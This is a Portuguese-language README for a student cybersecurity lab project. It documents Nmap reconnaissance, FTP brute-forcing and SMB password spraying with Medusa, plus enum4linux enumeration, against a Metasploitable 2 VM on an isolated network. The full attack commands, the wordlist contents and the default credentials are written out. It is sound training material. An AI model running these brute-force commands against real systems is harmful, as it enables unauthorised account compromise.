# 🛡️ Simulação de Ataques de Força Bruta e Enumeração com Medusa (Kali Linux & Metasploitable 2)

**Desafio de Projeto — DIO (Digital Innovation One)**

Laboratório prático de cibersegurança ofensiva focado em reconhecimento de serviços, ataques de força bruta (*brute-force*), *password spraying*, enumeração de usuários e análise de contramedidas defensivas.

> ⚠️ **Aviso Legal e Ético:** Este projeto foi executado exclusivamente em um ambiente de laboratório isolado (`lab-net` no VirtualBox), utilizando máquinas virtuais sob controle próprio e destinadas a fins educacionais. As técnicas documentadas aqui devem ser aplicadas apenas em sistemas autorizados.

## 🎯 Objetivos do Desafio

- Configurar um ambiente virtualizado isolado entre Kali Linux e Metasploitable 2.
- Realizar o reconhecimento ativo de portas e serviços com Nmap.
- Criar *wordlists* personalizadas de usuários e senhas para testes controlados.
- Executar ataques de força bruta contra o serviço FTP utilizando o Medusa e validar o acesso.
- Enumerar contas e compartilhamentos SMB com `enum4linux` e executar *password spraying* com Medusa (`smbnt`).
- Propor medidas práticas de mitigação e endurecimento (*hardening*) para os serviços avaliados.



## 🖥️ Arquitetura do Laboratório

O ambiente foi estruturado no **Oracle VirtualBox** utilizando uma **Rede Interna (`lab-net`)** para garantir que a máquina vulnerável não fique exposta à rede local ou à internet:

| Máquina Virtual | Função | Sistema Operacional | Interface de Rede | Endereço IP |
| ----- | ----- | ----- | ----- | ----- |
| **Kali Linux** | Atacante / Auditor | Kali Linux (64-bit) | Adaptador 1 (`lab-net`) | `192.168.50.10` |
| **Metasploitable 2** | Alvo Vulnerável | Linux (Ubuntu/Debian lab) | Adaptador 1 (`lab-net`) | `192.168.50.20` |

![Ping](images/img1.png)

> **Comando utilizado:** `ping -c 3 192.168.50.20`

### Reconhecimento com Nmap

| Porta | Estado | Serviço | Versão Observada |
| ----- | ----- | ----- | ----- |
| `21/tcp` | `open` | `ftp` | `vsftpd 2.3.4` |
| `22/tcp` | `open` | `ssh` | `OpenSSH 4.7p1 Debian 8ubuntu1` |
| `80/tcp` | `open` | `http` | `Apache httpd 2.2.8 ((Ubuntu) DAV/2)` |
| `139/tcp` | `open` | `netbios-ssn` | `Samba smbd 3.X - 4.X` |
| `445/tcp` | `open` | `netbios-ssn` | `Samba smbd 3.X - 4.X` |

![Nmap](images/img2.png)

> **Comando utilizado:** `nmap -sV -p 21,22,80,139,445 192.168.50.20`

### Execução do Ataque com Medusa

```bash
medusa -h 192.168.50.20 -U ~/desafio-medusa/wordlists/users.txt -P ~/desafio-medusa/wordlists/pass.txt -M ftp -t 4
```

![Medusa FTP](images/img3.png)

> **Comando utilizado:** `medusa -h 192.168.50.20 -U ~/desafio-medusa/wordlists/users.txt -P ~/desafio-medusa/wordlists/pass.txt -M ftp -t 4`

### Validação de Acesso via Cliente FTP

```bash
ftp 192.168.50.20

```

![FTP Login](images/img4.png)

> **Comando utilizado:** `ftp 192.168.50.20` (login com `msfadmin` / `msfadmin` até `230 Login successful.`)



### Enumeração SMB com `enum4linux`

```bash
enum4linux -U 192.168.50.20

```

![Enum4linux](images/img5.png)
![Enum4linux](images/img6.png)

> **Comando utilizado:** `enum4linux -U 192.168.50.20`

### *Password Spraying* com Medusa (`smbnt`)

```bash
printf "user\nmsfadmin\nservice\n" > ~/desafio-medusa/wordlists/smb_users.txt
printf "password\n123456\nWelcome123\nmsfadmin\n" > ~/desafio-medusa/wordlists/senhas_spray.txt
medusa -h 192.168.50.20 -U ~/desafio-medusa/wordlists/smb_users.txt -P ~/desafio-medusa/wordlists/senhas_spray.txt -M smbnt -t 2 -T 50

```

![Medusa SMB](images/img7.png)

> **Comando utilizado:** `medusa -h 192.168.50.20 -U ~/desafio-medusa/wordlists/smb_users.txt -P ~/desafio-medusa/wordlists/senhas_spray.txt -M smbnt -t 2 -T 50`

### Validação de Compartilhamentos com `smbclient`

```bash
smbclient -L //192.168.50.20 -U msfadmin%msfadmin

```

![Smbclient](images/img8.png)

> **Comando utilizado:** `smbclient -L //192.168.50.20 -U msfadmin%msfadmin`


## 📁 Estrutura do Repositório

```text
.
├── README.md
├── images/
│   ├── img1.png
│   ├── img2.png
│   ├── img3.png
│   ├── img4.png
│   ├── img5.png
│   ├── img6.png
│   ├── img7.png
│   └── img8.png
└── wordlists/
    ├── users.txt
    ├── pass.txt
    ├── smb_users.txt
    └── senhas_spray.txt
```
